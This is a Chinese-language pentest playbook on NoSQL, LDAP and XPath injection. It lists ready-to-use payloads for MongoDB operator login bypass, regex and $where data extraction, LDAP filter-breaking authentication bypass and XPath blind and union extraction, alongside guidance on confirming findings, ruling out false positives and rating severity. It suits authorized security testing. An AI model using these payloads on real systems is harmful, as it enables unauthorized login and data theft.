# NoSQL / LDAP / XPath 注入三合一

> 来源: round16 外部研究 2026-11-14（素材 research-injection-families §3-§4（运维工作区 samples））。CWE-943（NoSQL）/CWE-90（LDAP）/CWE-643（XPath）。三族共同点：判据先立对照，恒真条件必须配恒假对照。

## 一、NoSQL（MongoDB / ES）

### 1. MongoDB 语法注入三步定论
```
category='            → 语法错（未过滤）
category=\'           → 错消失（引号是语法边界）
category=fizzy' && 0 && 'x   → 无结果
category=fizzy' && 1 && 'x   → 有结果   ⇒ 布尔可控，确认注入
```
null 截断 `fizzy'%00`（依赖 driver/版本，值得一试）；重复键覆盖（仅「字符串拼接后再解析 JSON」的宽松 parser 成立）。

### 2. 操作符家族（operator injection，现代部署主战场）
| 符 | 用途 |
|---|---|
| `$ne` | 登录绕过最快一枪：`username[$ne]=toto&password[$ne]=toto`（PHP 方括号/Express qs 同构；Header 也可 `X-User: {"$ne":null}`） |
| `$regex` | 逐字符/长度：`{"username":{"$eq":"admin"},"password":{"$regex":"^a"}}`、`".{25}"` |
| `$in/$nin` | 定向 `{"$in":["admin","administrator"]}` |
| `$where` | JS 布尔/时间/报错——**现代部署常关服务端 JS**（noscripting），不生效≠无洞，转 $regex/$ne 面 |

### 3. 数据抽取
`$where` 布尔化 `admin' && this.password[0]=='a' || 'a'=='b`；字段枚举 `{"$where":"Object.keys(this)[0].match('^.{0}a.*')"}`；**报错外带（最强，应用回显 DB 错时）**：`{"$where":"this.username='bob'&&this.password=='pwd'; throw new Error(JSON.stringify(this));"}`——错误里出现文档字段原文才算。
Timing：Mongo 服务端 JS 无 sleep()——用 CPU 忙等 `var d=new Date(); do{var c=new Date();}while(c-d<5000); return true;`；条件化+3 次复现。

### 4. Node 特有 + ES 真相
- 类型混淆：后端期望 string 拿到 object 即操作符执行；**Mongoose `populate().match` 两个 CVE（CVE-2024-53900 / CVE-2025-23061 9.0）**——match 顶层/嵌套 `$where` 在应用进程内 eval（无 Mongo 沙箱）→ Node 进程 RCE；修复 8.9.5+。
- Elasticsearch：保留字符 `) " \ /` 单独打报错=输入进 query_string；`q=owner:admin`、`_exists_:password`、`secret_token:a*` 前缀 oracle。**Painless 脚本≠RCE**：官方 allowlist 沙箱禁文件系统/网络，Seccomp/ActiveProcessLimit 阻止起进程——`1+1` 执行只支持「未授权数据读取/DoS」定级，厂商「RCE 9.8」是营销口径。

### 5. 假点
`'` 报错就判洞（要补 `\'` 复原）；恒真返回全部可能是"不限分类"默认行为（配 `&&0&&` 对照）；`$where` 不生效≠无洞；Painless 成功≠RCE；`$regex=.*` 与 `^zzz` 无差异时结果不可信；登录绕过≠数据泄露（要证明登录后看到谁的数据）。

## 二、LDAP 注入

### 1. 过滤器形状（RFC 4515；`(&)`/`(|)` 无子过滤器不合法，不能当恒真）
最小探针 `user=*&password=*`。登录绕过按目标实现选形状：
```
user=*)(&           → OpenLDAP（只执行第一个过滤器→判真）
user=*)(|(&         → ADAM/LDS（抛错）
user=*)(|(password=*   → SunOne（两个都执行）
username=admin)(!(&(|  → 密码校验被中和
```
**服务端差异是定论前提**：同一 payload 在不同目录结论相反，报告必须写目录类型。
通配符点：`user=*` 返回多条=结果集放大（AD/通讯录）；`*)(ATTRIBUTE=*` 逐属性枚举（userPassword/sn/mail…）。

### 2. 盲注与真实边界
前缀 oracle：`(&(sn=administrator)(password=A*))` 逐字符；`userPassword` 是 OCTET STRING——普通 `A*` 不出结果时改 `userPassword:2.5.13.18:=\xx` 字节序比较。时间 oracle：search-then-bind 的 0 命中 vs 命中但密码错多一次往返（同错密码打 N 次比稳定差，需日志佐证）。
**核心判据：只放大搜索 ≠ 绕过 bind**。真实案例 Roxy-WI CVE-2026-33432（High，4.0=7.7）：`{"login":")(uid=","pass":"<任意真实用户密码>"}` → 匹配目录第一对象并以之签发 JWT——需要先有一个普通 LDAP 账号密码。匿名 bind 成功（`{"login":"*","pass":""}`）可能是目录配置问题不是注入。

### 3. 假点
密码被哈希后 bind（`*` 在密码字段无效，不能据此判有/无洞）；`*` 在通讯录搜索框本来合法（用 `*)(` 结构字符证拼接）；`%252A` 双重解码需服务端真有二次解码；LDAP 天花板=认证绕过+目录读取，鲜有 RCE，别按 RCE 报。

## 三、XPath 注入

### 1. 判别
探针三连 `' or '1'='1` / `" or "1"="1` / `' or ''='`；单引号导致解析错=语法边界确认（XPath 无 `--` 注释，靠引号配平）。结构探测（无需知标签名）：`and count(/*) = 1`、`and name(/*[1]) = "root"`、`substring(name(/*[1]/*[1]),1,1)="a"`。

### 2. 盲注与硬限制
布尔盲注：`' or substring((//user[1]/child::node()[1]),1,1)="a" or ''='`。一次拿全量（`|` 并集+恒真谓词）：`')] | //user/password[('')=('`。读文件：`doc('file:///protected/secret.xml')`（条件性）。
**硬限制（防误报必记）**：`doc()/doc-available()` 是 **XSLT/XQuery 函数非 XPath 1.0 核心**——纯 javax.xml.xpath/XPathNavigator 环境**没有** doc()，OOB 断言会全假，须现场确认；XPath **没有通用 sleep()**（时间通道仅 Saxon/Xalan 的 Java 扩展成立，如 `java.lang.Thread.sleep(5000)`）——默认按布尔盲注设计。XPath 1.0 无 `string-to-codepoints`（2.0+），函数用错会误判「无注入」。

### 3. 假点与定级
XML 解析错≠XPath 注入；认证走 SQL、XML 只存配置时登录变化与 XPath 无关；布尔 oracle 必须先建差异（`count(//user)=1` vs `=999`）。定级：认证绕过=高危，仅 schema 探测=中危（按 CWE-643 + 实际数据面，无近期 CVE 样本）。

## 关联

- `references/playbooks/oob-detection.md`（带外判活合同）
- `injection-test.md`（SQL 族）、`command-injection-test.md`（命令注入）
